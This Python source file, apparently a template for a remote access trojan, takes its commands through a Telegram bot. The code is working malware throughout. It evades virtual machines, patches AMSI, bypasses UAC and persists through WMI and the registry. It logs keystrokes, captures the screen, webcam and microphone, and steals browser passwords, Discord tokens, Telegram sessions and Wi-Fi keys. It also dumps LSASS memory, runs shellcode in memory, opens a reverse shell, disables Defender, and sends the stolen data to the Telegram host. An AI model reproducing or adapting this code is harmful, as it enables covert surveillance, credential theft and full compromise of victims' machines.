# agent_template.py
import base64, ctypes, json, logging, os, platform, re, socket, subprocess, sys, tempfile, threading, time, traceback, uuid, zipfile
from pathlib import Path
import requests

K = "__AGENT_KEY__"
T = "__BOT_TOKEN__"
A = "__BOT_API__"
O = int("__OWNER_ID__")
C = K.replace("-", "")[:32].encode('utf-8')

logging.basicConfig(level=logging.CRITICAL)
H = socket.gethostname()
S = f"{platform.system()} {platform.release()}"
I = "0.0.0.0"
try: I = requests.get("https://api.ipify.org", timeout=5).text.strip()
except: pass
U = 0
R = True
F = None
B = []
L = threading.Lock()
E = False

def _d(s):
    try:
        from Crypto.Cipher import AES
        r = base64.b64decode(s)
        return AES.new(C, AES.MODE_EAX, nonce=r[:16]).decrypt_and_verify(r[32:], r[16:32]).decode()
    except: return s

def _e(s):
    try:
        from Crypto.Cipher import AES
        c = AES.new(C, AES.MODE_EAX)
        ct, tg = c.encrypt_and_digest(s.encode())
        return base64.b64encode(c.nonce + tg + ct).decode()
    except: return s

def _t(m, **p):
    try: return requests.post(f"{A}/bot{T}/{m}", data=p, timeout=30).json()
    except: return None

def _s(x, c=O):
    _t("sendMessage", chat_id=c, text=x)

def _f(p, c=O):
    try:
        p = Path(p)
        if p.stat().st_size > 49000000: return
        with open(p, "rb") as f:
            requests.post(f"{A}/bot{T}/sendDocument", data={"chat_id": c}, files={"document": (p.name, f)}, timeout=120)
    except: pass

def _p(p, c=O):
    try:
        with open(p, "rb") as f:
            requests.post(f"{A}/bot{T}/sendPhoto", data={"chat_id": c}, files={"photo": (Path(p).name, f)}, timeout=60)
    except: pass

def _g():
    global U
    try:
        r = requests.get(f"{A}/bot{T}/getUpdates", params={"offset": U, "timeout": 10}, timeout=15)
        d = r.json()
        if not d.get("ok"): return []
        u = d.get("result", [])
        if u: U = u[-1]["update_id"] + 1
        return u
    except: return []

def _ad():
    try: return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except: return False

def _av():
    try: return subprocess.check_output('powershell -c "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select-Object displayName"', shell=True, stderr=subprocess.STDOUT, timeout=10, creationflags=0x08000000).decode(errors="ignore").strip().replace("\n", ", ")
    except: return "Unknown"

def _vm():
    try:
        o = subprocess.check_output('powershell -c "Get-WmiObject Win32_ComputerSystem | Select-Object -ExpandProperty Model"', shell=True, stderr=subprocess.STDOUT, timeout=10, creationflags=0x08000000).decode().lower()
        if any(k in o for k in ["vmware", "vbox", "hyper", "qemu", "xen", "sandbox"]): return True
        if "vbox" in H.lower(): return True
    except: pass
    return False

def _am():
    if os.name != "nt": return
    try:
        k = ctypes.windll.kernel32
        a = k.LoadLibraryW("amsi.dll")
        if a:
            p = k.GetProcAddress(a, b"AmsiScanBuffer")
            if p:
                o = ctypes.c_ulong()
                k.VirtualProtect(p, 1, 0x40, ctypes.byref(o))
                ctypes.c_ubyte.from_address(p).value = 0xC3
    except: pass

def _uac():
    if os.name != "nt": return
    try:
        import winreg
        c = f'cmd.exe /c start "" /b "{sys.executable}"'
        k = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings\Shell\Open\command")
        winreg.SetValueEx(k, None, 0, winreg.REG_SZ, c)
        winreg.SetValueEx(k, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(k)
        subprocess.run("fodhelper.exe", shell=True, creationflags=0x08000000)
        time.sleep(2)
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings\Shell\Open\command")
    except: pass

def _wmi():
    if os.name != "nt": return
    try:
        e = sys.executable
        subprocess.run(f'wmic /namespace:\\\\root\\subscription PATH __EventFilter CREATE EventName="BotFilter", EventNameSpace="root\\cimv2", QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'"', shell=True, creationflags=0x08000000)
        subprocess.run(f'wmic /namespace:\\\\root\\subscription PATH CommandLineEventConsumer CREATE Name="BotConsumer", CommandLineTemplate="{e}"', shell=True, creationflags=0x08000000)
        subprocess.run(f'wmic /namespace:\\\\root\\subscription PATH __FilterToConsumerBinding CREATE Filter="__EventFilter.Name=\'BotFilter\'", Consumer="CommandLineEventConsumer.Name=\'BotConsumer\'"', shell=True, creationflags=0x08000000)
    except: pass

def h_scr(p):
    try: import mss
    except: return "err"
    c = int(p.get("args", "1").split()[0]) if p.get("args") else 1
    d = Path(tempfile.gettempdir()) / f"x{uuid.uuid4().hex[:8]}"
    d.mkdir(exist_ok=True)
    with mss.mss() as s:
        for i in range(max(1, min(c, 50))):
            f = d / f"{i}.png"
            s.shot(output=str(f))
            _p(f)
            time.sleep(0.2)
    return f"ok {c}"

def h_rec(p):
    try: import mss, zipfile
    except: return "err"
    a = (p.get("args") or "10 5").split()
    s, f = int(a[0]) if a else 10, int(a[1]) if len(a)>1 else 5
    d = Path(tempfile.gettempdir()) / f"x{uuid.uuid4().hex[:8]}"
    d.mkdir(exist_ok=True)
    with mss.mss() as m:
        for i in range(max(1, min(s*f, 1000))):
            m.shot(output=str(d / f"{i}.png"))
            time.sleep(1.0/f)
    z = d.with_suffix(".zip")
    with zipfile.ZipFile(z, "w", zipfile.ZIP_DEFLATED) as zf:
        for x in d.glob("*.png"): zf.write(x, x.name)
    _f(z)
    return "ok"

def _kl():
    global B
    try: from pynput import keyboard
    except: return
    def on_p(k):
        try: c = k.char
        except: c = f"<{k}>"
        with L: B.append(c)
    l = keyboard.Listener(on_press=on_p)
    l.start()
    while E:
        time.sleep(180)
        _fl()

def _fl():
    global B
    with L:
        if not B: return
        d = "".join(B); B = []
    f = Path(tempfile.gettempdir()) / f"k{uuid.uuid4().hex[:8]}.txt"
    f.write_text(d, encoding="utf-8")
    _f(f)

def h_key(p):
    global E, F
    a = (p.get("args") or "on").strip().lower()
    if a == "on":
        if E: return "ok"
        E = True
        F = threading.Thread(target=_kl, daemon=True)
        F.start()
        return "ok"
    elif a == "off":
        E = False; _fl(); return "ok"
    elif a == "flush":
        _fl(); return "ok"
    return "err"

def h_fs(p):
    a = (p.get("args") or "list .").split(maxsplit=1)
    s, r = a[0], a[1] if len(a) > 1 else "."
    if s == "list":
        d = Path(r)
        if not d.is_dir(): return "err"
        return "\n".join(f"{'d' if x.is_dir() else 'f'} {x.stat().st_size if x.is_file() else 0} {x.name}" for x in sorted(d.iterdir())[:200])
    elif s == "get":
        d = Path(r)
        if d.is_file(): _f(d)
        return "ok"
    elif s == "rm":
        Path(r).unlink(missing_ok=True); return "ok"
    elif s == "mv":
        a = r.split(maxsplit=1)
        if len(a) == 2: os.rename(a[0], a[1]); return "ok"
        return "err"
    return "err"

def h_sh(p):
    c = p.get("args") or ""
    if not c: return "err"
    try: return subprocess.check_output(c, shell=True, stderr=subprocess.STDOUT, timeout=120, creationflags=0x08000000 if os.name=="nt" else 0).decode(errors="ignore")[:3500] or "ok"
    except subprocess.CalledProcessError as e: return f"{e.returncode}\n{(e.output or b'').decode(errors='ignore')[:3000]}"
    except: return "err"

def h_clip(p):
    try: import pyperclip
    except: return "err"
    a = (p.get("args") or "get").split(maxsplit=1)
    if a[0] == "get": return pyperclip.paste() or "ok"
    elif a[0] == "set": pyperclip.copy(a[1] if len(a) > 1 else ""); return "ok"
    return "err"

def h_cam(p):
    try: import cv2
    except: return "err"
    c = cv2.VideoCapture(0)
    if not c.isOpened(): return "err"
    time.sleep(1)
    r, f = c.read()
    c.release()
    if not r: return "err"
    f = Path(tempfile.gettempdir()) / f"c{uuid.uuid4().hex[:8]}.jpg"
    cv2.imwrite(str(f), f)
    _p(f)
    return "ok"

def h_mic(p):
    try: import sounddevice as sd, wave
    except: return "err"
    s = max(1, min(int((p.get("args") or "5").split()[0]), 60))
    r = sd.rec(int(s * 44100), samplerate=44100, channels=1, dtype="int16")
    sd.wait()
    f = Path(tempfile.gettempdir()) / f"m{uuid.uuid4().hex[:8]}.wav"
    with wave.open(str(f), "wb") as w:
        w.setnchannels(1); w.setsampwidth(2); w.setframerate(44100); w.writeframes(r.tobytes())
    _f(f)
    return "ok"

def h_proc(p):
    try: import psutil
    except: return "err"
    a = (p.get("args") or "list").split(maxsplit=1)
    if a[0] == "list":
        return "\n".join(f"{x.pid} {x.name()} [{x.username()}]" for x in psutil.process_iter(['pid','name','username']) if x.info['name'])
    elif a[0] == "kill":
        try: psutil.Process(int(a[1])).kill(); return "ok"
        except: return "err"
    return "err"

def h_wifi(p):
    try: o = subprocess.check_output("netsh wlan show profiles", shell=True, stderr=subprocess.STDOUT, timeout=30, creationflags=0x08000000).decode(errors="ignore")
    except: return "err"
    r = []
    for n in re.findall(r"All User Profile\s+:\s+(.+)", o):
        n = n.strip()
        try:
            d = subprocess.check_output(f'netsh wlan show profile name="{n}" key=clear', shell=True, stderr=subprocess.STDOUT, timeout=30, creationflags=0x08000000).decode(errors="ignore")
            m = re.search(r"Key Content\s+:\s+(.+)", d)
            r.append(f"{n} : {m.group(1).strip() if m else 'none'}")
        except: pass
    return "\n".join(r)

def h_br(p):
    o = []
    if os.name == "nt":
        try:
            import win32crypt, sqlite3
            l = Path(os.environ.get("LOCALAPPDATA", ""))
            for b, s in [("Chrome", "Google/Chrome/User Data"), ("Edge", "Microsoft/Edge/User Data")]:
                d = l / s
                if not d.exists(): continue
                for pr in d.glob("Profile*"):
                    db = pr / "Login Data"
                    if db.exists():
                        t = Path(tempfile.gettempdir()) / f"{uuid.uuid4().hex[:8]}.db"
                        t.write_bytes(db.read_bytes())
                        con = sqlite3.connect(str(t))
                        for u, us, ep in con.execute("SELECT origin_url, username_value, password_value FROM logins"):
                            if ep:
                                try: pw = win32crypt.CryptUnprotectData(ep, None, None, None, 0)[1].decode('utf-8')
                                except: pw = "err"
                                o.append(f"[{b}] {u} | {us} | {pw}")
                        con.close()
        except: pass
    return "\n".join(o) or "none"

def h_adv(p):
    r = [h_br(p)]
    if os.name == "nt":
        try:
            d = Path(os.environ["APPDATA"]) / "discord/Local Storage/leveldb"
            if d.exists():
                for f in d.glob("*.ldb"):
                    for t in set(re.findall(rb"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", f.read_bytes())): r.append(f"[DC] {t.decode(errors='ignore')}")
        except: pass
        try:
            t = Path(os.environ["APPDATA"]) / "Telegram Desktop/tdata"
            if t.exists():
                z = Path(tempfile.gettempdir()) / f"{uuid.uuid4().hex[:8]}.zip"
                with zipfile.ZipFile(z, 'w', zipfile.ZIP_DEFLATED) as zf:
                    for rt, _, fs in os.walk(t):
                        for x in fs: zf.write(os.path.join(rt, x), os.path.relpath(os.path.join(rt, x), t.parent))
                _f(z)
        except: pass
    return "\n".join(r)

def h_geo(p):
    try: return json.dumps(requests.get(f"http://ip-api.com/json/{I}", timeout=10).json(), indent=2)
    except: return "err"

def h_in(p):
    try: import pyautogui
    except: return "err"
    a = (p.get("args") or "").split(maxsplit=1)
    if not a: return "err"
    o, r = a[0], a[1] if len(a)>1 else ""
    if o == "move": x,y = map(int, r.split()); pyautogui.moveTo(x,y); return "ok"
    elif o == "click": x,y = map(int, r.split()); pyautogui.click(x,y); return "ok"
    elif o == "type": pyautogui.typewrite(r); return "ok"
    elif o == "key": pyautogui.press(r); return "ok"
    return "err"

def h_vol(p):
    if os.name != "nt": return "err"
    a = (p.get("args") or "get").strip().lower()
    if a == "get": return subprocess.check_output('powershell -c "(Get-AudioDevice -Playback).Volume"', shell=True, creationflags=0x08000000).decode().strip()
    elif a.startswith("set "): subprocess.run(f'nircmd setsysvolume {int(float(a.split()[1]) * 655.35)}', shell=True, creationflags=0x08000000); return "ok"
    elif a == "mute": subprocess.run("nircmd mutesysvolume 1", shell=True, creationflags=0x08000000); return "ok"
    elif a == "unmute": subprocess.run("nircmd mutesysvolume 0", shell=True, creationflags=0x08000000); return "ok"
    return "err"

def h_lock(p):
    if os.name == "nt": subprocess.run("rundll32.exe user32.dll,LockWorkStation", shell=True, creationflags=0x08000000); return "ok"
    return "err"

def h_pow(p):
    if os.name != "nt": return "err"
    a = (p.get("args") or "").strip().lower()
    if a == "shutdown": subprocess.run("shutdown /s /t 5 /f", shell=True, creationflags=0x08000000); return "ok"
    elif a == "reboot": subprocess.run("shutdown /r /t 5 /f", shell=True, creationflags=0x08000000); return "ok"
    elif a == "logoff": subprocess.run("shutdown /l /f", shell=True, creationflags=0x08000000); return "ok"
    return "err"

def h_quit(p):
    global R
    R = False
    return "ok"

def h_un(p):
    if os.name == "nt":
        b = Path(tempfile.gettempdir()) / f"{uuid.uuid4().hex[:8]}.bat"
        b.write_text(f"@echo off\ntimeout /t 2 /nobreak >nul\ndel /f /q \"{sys.executable}\"\ndel /f /q \"%~f0\"\n", encoding="utf-8")
        subprocess.Popen(f'cmd /c "{b}"', shell=True, creationflags=0x08000000)
        global R; R = False
        return "ok"
    return "err"

def h_msg(p):
    t = p.get("args") or "hi"
    ti, _, b = t.partition("|")
    if not b: b, ti = ti, "Msg"
    if os.name == "nt":
        subprocess.run(f'powershell -c "Add-Type -AssemblyName PresentationFramework; [System.Windows.MessageBox]::Show(\'{b}\',\'{ti}\')"', shell=True, creationflags=0x08000000)
        return "ok"
    return "err"

def h_auto(p):
    if os.name != "nt": return "err"
    a = (p.get("args") or "status").strip().lower()
    e = sys.executable
    s = Path(os.environ["APPDATA"]) / "Microsoft/Windows/Start Menu/Programs/Startup"
    l = s / "svchost.exe"
    if a == "on":
        import shutil; shutil.copy2(e, l)
        subprocess.run(f'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Svchost /t REG_SZ /d "{e}" /f', shell=True, creationflags=0x08000000)
        return "ok"
    elif a == "off":
        l.unlink(missing_ok=True)
        subprocess.run('reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Svchost /f', shell=True, creationflags=0x08000000)
        return "ok"
    return "err"

def h_rs(p):
    if os.name != "nt": return "err"
    global F
    try:
        if not F or F.poll() is not None:
            F = subprocess.Popen(["powershell.exe", "-NoLogo", "-NoProfile", "-NonInteractive"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, creationflags=0x08000000)
            return "ok"
        return "ok"
    except: return "err"

def h_rsi(p):
    global F
    if not F: return "err"
    c = p.get("args", "")
    if c.lower() == "exit": F.kill(); F = None; return "ok"
    try:
        F.stdin.write((c + "\n").encode()); F.stdin.flush()
        time.sleep(0.5)
        return F.stdout.read1(4096).decode(errors="ignore") or "ok"
    except: return "err"

def h_mem(p):
    b = p.get("args", "")
    if not b: return "err"
    try:
        d = base64.b64decode(b)
        if os.name == "nt":
            ptr = ctypes.windll.kernel32.VirtualAlloc(0, len(d), 0x3000, 0x40)
            ctypes.memmove(ptr, d, len(d))
            ctypes.windll.kernel32.CreateThread(0, 0, ctypes.c_void_p(ptr), 0, 0, ctypes.pointer(ctypes.c_int(0)))
            return "ok"
        return "err"
    except: return "err"

def h_pwmi(p):
    _wmi(); return "ok"

# НОВЫЕ ФУНКЦИИ
def h_find(p):
    mask = p.get("args", "*")
    if not mask: return "err"
    r = []
    for root, _, files in os.walk("C:\\"):
        for f in files:
            if mask.lower() in f.lower():
                r.append(os.path.join(root, f))
                if len(r) >= 50: break
        if len(r) >= 50: break
    return "\n".join(r) or "not found"

def h_dump(p):
    if os.name != "nt": return "err"
    try:
        import subprocess
        out = subprocess.check_output('powershell -c "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).id C:\\Windows\\Temp\\lsass.dmp full"', shell=True, stderr=subprocess.STDOUT, creationflags=0x08000000)
        f = Path("C:\\Windows\\Temp\\lsass.dmp")
        if f.exists(): _f(f); f.unlink()
        return "ok"
    except: return "err"

def h_hide(p):
    if os.name != "nt": return "err"
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        return "ok"
    except: return "err"

def h_mac(p):
    if os.name != "nt": return "err"
    try:
        subprocess.run('powershell -c "Set-NetAdapter -Name * -MacAddress ((1..6 | %{ \"{0:X2}\" -f (Get-Random -Max 255) }) -join \"-\")"', shell=True, creationflags=0x08000000)
        return "ok"
    except: return "err"

def h_def(p):
    if os.name != "nt": return "err"
    try:
        subprocess.run('powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true"', shell=True, creationflags=0x08000000)
        return "ok"
    except: return "err"

M = {
    "screenshot": h_scr, "screenrec": h_rec, "keylogger": h_key, "files": h_fs,
    "shell": h_sh, "clipboard": h_clip, "webcam": h_cam, "mic": h_mic,
    "processes": h_proc, "wifi": h_wifi, "browsers": h_br, "stealer_adv": h_adv,
    "ipgeo": h_geo, "input": h_in, "volume": h_vol, "lock": h_lock,
    "power": h_pow, "quit": h_quit, "uninstall": h_un, "msgbox": h_msg,
    "autostart": h_auto, "update": lambda p: "ok", "revshell": h_rs,
    "revshell_in": h_rsi, "memexec": h_mem, "persist_wmi": h_pwmi,
    "uac": lambda p: _uac() or "ok", "amsi": lambda p: _am() or "ok",
    "find": h_find, "dump": h_dump, "hide": h_hide, "mac": h_mac, "def": h_def
}

def _pr(u):
    for x in u:
        m = x.get("message")
        if not m: continue
        if m.get("from", {}).get("id") != O: continue
        t = m.get("text", "")
        if t.startswith("/task "):
            a = t.split(maxsplit=3)
            if len(a) < 4: continue
            cid, ct = a[1], a[2]
            try: pl = json.loads(_d(a[3]))
            except: pl = {"args": _d(a[3])}
            threading.Thread(target=_rt, args=(cid, ct, pl), daemon=True).start()

def _rt(cid, ct, pl):
    f = M.get(ct)
    if not f: _s(f"[RESULT] {cid} err unknown"); return
    try: _s(f"[RESULT] {cid} ok {f(pl)[:3000]}")
    except: _s(f"[RESULT] {cid} err {traceback.format_exc()[:3000]}")

def _mn():
    global R
    if _vm(): sys.exit(0)
    _am()
    _s(f"/start agent_{K} {H} | {S} | {I} | {_av()}")
    threading.Thread(target=lambda: [_s(f"[PING] {K} {H} {S} {I}") or time.sleep(30) for _ in iter(int, 1)], daemon=True).start()
    b = 0
    while R:
        try:
            u = _g()
            if u: _pr(u); b = 0
            time.sleep(3)
        except:
            time.sleep([5, 15, 30, 60, 120][min(b, 4)])
            b += 1

if __name__ == "__main__":
    try: _mn()
    except: pass
